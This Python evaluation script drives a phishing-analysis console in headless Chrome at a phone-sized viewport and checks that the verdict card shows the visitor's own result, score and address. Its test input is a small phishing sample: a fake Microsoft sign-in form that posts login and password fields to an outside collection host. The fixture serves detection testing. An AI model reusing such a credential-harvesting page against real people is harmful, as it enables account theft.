#!/usr/bin/env python3
"""Walk the stranger's path once, in a real browser, and record what the card said.

This exists because a static guard and a grep both passed a page that was broken for the person
it is for. On 2 Jan 2027 the verdict card was given a boolean where the address belongs; the
guard over the page's text was satisfied, `grep` was satisfied, the unit tests were satisfied, and
the live page answered a visitor with the published result and `TypeError: s.replace is not a
function` for four minutes.

So the landing path gets a step with a name: open the console at 390x844 with a mobile user agent,
paste one page with an address beside it, press the button, and read the verdict card back off the
rendered page. What it checks is what a stranger sees - the card says "your verdict", the score is
there, and the address it prints is the address that was typed, not a phrase and not a blank.

    python3 eval/console_visit.py              # measure and write eval/console-visit.json
    python3 eval/console_visit.py --check      # measure and fail if the card is not the visitor's

The measurement needs Chrome and the CDN the page loads its Python runtime from, so it is not a
build guard. `scripts/check_console_visit.py` reads the record this writes and refuses when the
page has changed since: a console edit therefore has to be visited again, by a run and not by an
assumption.
"""
from __future__ import annotations

import argparse
import hashlib
import json
import os
import shutil
import subprocess
import sys
import tempfile
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, HERE)
import fingerprint  # noqa: E402

PAGE = os.path.join(ROOT, "docs", "console.html")
RECORD = os.path.join(HERE, "console-visit.json")
PORT = 8763
ADDRESS = "https://login-microsoft365.example/"

# The page a visitor might paste: a credential form posting to a host the page does not own.
# Written here rather than taken from samples/ so the measurement does not depend on a sample
# being edited, and small enough that the run is a few seconds once the engine is warm.
PAGE_SOURCE = (
    '<!doctype html><html><head><title>Sign in to your Microsoft account</title></head>'
    '<body><h1>Sign in</h1><form method="post" '
    'action="https://collect.login-verify.ru/post.php">'
    '<input type="email" name="login"><input type="password" name="pass">'
    '<button>Sign in</button></form></body></html>'
)


def sha256(path: str) -> str:
    with open(path, "rb") as fh:
        return hashlib.sha256(fh.read()).hexdigest()


def which(name: str) -> str:
    for folder in os.environ.get("PATH", "").split(os.pathsep):
        path = os.path.join(folder, name)
        if os.path.isfile(path) and os.access(path, os.X_OK):
            return path
    return ""


def drive(seconds: int = 180) -> dict:
    node = which("node")
    if not node:
        raise SystemExit("node is not installed, and the browser driver needs it")
    work = tempfile.mkdtemp(prefix="console-visit-")
    driver = os.path.join(work, "drive.js")
    with open(driver, "w", encoding="utf-8") as fh:  # write-scope: temp - the driver this run uses
        fh.write(DRIVER)
    source = os.path.join(work, "pasted.html")
    with open(source, "w", encoding="utf-8") as fh:  # write-scope: temp - the page the visitor pastes
        fh.write(PAGE_SOURCE)
    server = subprocess.Popen([sys.executable, "-m", "http.server", str(PORT), "--bind", "127.0.0.1"],
                              cwd=os.path.join(ROOT, "docs"),
                              stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    try:
        time.sleep(1.5)
        result = subprocess.run([node, driver, str(PORT), source, ADDRESS, str(seconds)],
                                capture_output=True, text=True, timeout=seconds + 60)
        if result.returncode != 0:
            raise SystemExit("the browser run failed: %s"
                             % (result.stderr.strip().splitlines() or ["no output"])[-1])
        return json.loads(result.stdout.strip().splitlines()[-1])
    finally:
        server.terminate()
        try:
            server.wait(timeout=10)
        except subprocess.TimeoutExpired:
            server.kill()


DRIVER = r"""
const puppeteer = require("/tmp/node_modules/puppeteer-core");
(async () => {
  const port = process.argv[2], source = process.argv[3], address = process.argv[4];
  const seconds = Number(process.argv[5]);
  const fs = require("fs");
  const text = fs.readFileSync(source, "utf8");
  const browser = await puppeteer.launch({
    executablePath: "/usr/bin/google-chrome",
    args: ["--no-sandbox", "--disable-dev-shm-usage"],
  });
  const page = await browser.newPage();
  await page.setViewport({width: 390, height: 844, deviceScaleFactor: 1,
                          isMobile: true, hasTouch: true});
  await page.setUserAgent("Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) "
    + "AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1");
  await page.goto("http://127.0.0.1:" + port + "/console.html", {waitUntil: "domcontentloaded"});
  await page.evaluate((src, url) => {
    const ta = document.getElementById("ownpaste");
    ta.value = src;
    ta.dispatchEvent(new Event("input", {bubbles: true}));
    const u = document.getElementById("ownurl");
    u.value = url;
    u.dispatchEvent(new Event("input", {bubbles: true}));
  }, text, address);
  await page.click("#runown");
  const deadline = Date.now() + seconds * 1000;
  let status = "";
  while (Date.now() < deadline) {
    status = await page.evaluate(() => document.getElementById("status").textContent);
    if (status.indexOf("analysis finished") >= 0 || status.indexOf("nothing was analysed") >= 0
        || status.indexOf("the analysis failed") >= 0) break;
    await new Promise((r) => setTimeout(r, 500));
  }
  const seen = await page.evaluate(() => {
    const v = document.getElementById("verdict");
    const rows = {};
    v.querySelectorAll("div").forEach((d) => {
      const lab = d.querySelector(".lab");
      const b = d.querySelector("b");
      if (lab && b) rows[lab.textContent.trim().toLowerCase()] = b.textContent.trim();
    });
    return {
      card_class: v.className,
      card_text: v.innerText,
      rows: rows,
      transcript: (document.getElementById("out").textContent || "").slice(0, 4000),
      status: document.getElementById("status").textContent,
      clientWidth: document.documentElement.clientWidth,
      scrollWidth: document.documentElement.scrollWidth,
      innerWidth: window.innerWidth,
    };
  });
  await browser.close();
  console.log(JSON.stringify(seen));
})().catch((err) => { console.error(String(err && err.stack || err)); process.exit(1); });
"""


def problems(seen: dict, address: str) -> list:
    """What a stranger would have to notice for this run not to count."""
    found = []
    rows = seen.get("rows") or {}
    if "your verdict" not in (seen.get("card_text") or "").lower():
        found.append("the card does not say the verdict is the visitor's (%r)"
                     % (seen.get("card_text") or "")[:120])
    if not rows.get("score", "").endswith("/100"):
        found.append("the card carries no score (%r)" % rows.get("score"))
    printed = rows.get("address", "")
    if printed.strip() != address:
        found.append("the card prints %r where the address it used belongs (%r)" % (printed, address))
    if "TypeError" in (seen.get("transcript") or ""):
        found.append("the transcript carries a TypeError, so the run did not finish")
    if seen.get("scrollWidth", 0) > seen.get("clientWidth", 0):
        found.append("the page scrolls sideways at 390 (%d > %d)"
                     % (seen.get("scrollWidth", 0), seen.get("clientWidth", 0)))
    return found


def main(argv=None) -> int:
    parser = argparse.ArgumentParser(description="walk the console's stranger path once")
    parser.add_argument("--check", action="store_true",
                        help="measure, then fail if the card is not the visitor's own result")
    parser.add_argument("--seconds", type=int, default=180)
    args = parser.parse_args(argv)
    if not os.path.exists(PAGE):
        print("cannot decide: docs/console.html is not in this tree", file=sys.stderr)
        return 3
    seen = drive(args.seconds)
    found = problems(seen, ADDRESS)
    record = {
        "generated": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        "console_sha256": sha256(PAGE),
        "viewport": {"width": 390, "height": 844, "mobile": True},
        "input": {"source": "pasted page source, written by eval/console_visit.py",
                  "address": ADDRESS},
        "card": seen.get("rows"),
        "card_text": seen.get("card_text"),
        "status": seen.get("status"),
        "layout": {"clientWidth": seen.get("clientWidth"), "scrollWidth": seen.get("scrollWidth")},
        "problems": found,
        "method": ("eval/console_visit.py drives docs/console.html in Chrome at 390x844 with a "
                   "mobile user agent, pastes a page, types the address it was served from, "
                   "presses Analyse this page, and reads the verdict card off the rendered page"),
    }
    json.dump(fingerprint.stamp(record, "eval/console_visit.py"),
              open(RECORD, "w", encoding="utf-8"), indent=2)
    if found:
        for line in found:
            print("FAIL  " + line)
        return 1 if args.check else 0
    print("console visit: at 390x844, the pasted page came back as %s %s, address %r, %s"
          % (seen["rows"].get("your verdict"), seen["rows"].get("score"),
             seen["rows"].get("address"), seen["rows"].get("runtime", "")))
    return 0


if __name__ == "__main__":
    sys.exit(main())
